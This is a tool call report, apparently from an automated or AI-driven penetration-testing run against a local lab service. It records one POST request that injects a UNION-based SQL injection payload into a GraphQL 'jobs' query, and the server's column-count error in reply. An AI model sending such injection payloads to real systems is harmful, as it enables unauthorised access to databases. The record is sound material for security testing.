# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: sqli_union_col1
- **Call ID**: 3IiZhi5dahlkeuFG1ZnMIHUInrh

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'' UNION SELECT 1-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (303 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 72

{"query":"{ jobs(jobType: \"normal' UNION SELECT 1-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 190ns, connect: 854.6µs, server: 7.979362ms, total: 9.339495ms
[info] response: HTTP/1.1 200 OK (body size: 186)
[info] response packet [size:312] saved to /home/djx/yakit-projects/temp/http-response-2497650734.txt
[info] response packet (312 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 07:57:49 GMT
server: uvicorn
content-type: application/json
Content-Length: 186

{"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 3}], "path": ["jobs"]}]}
``````````

## STDERR

(empty)
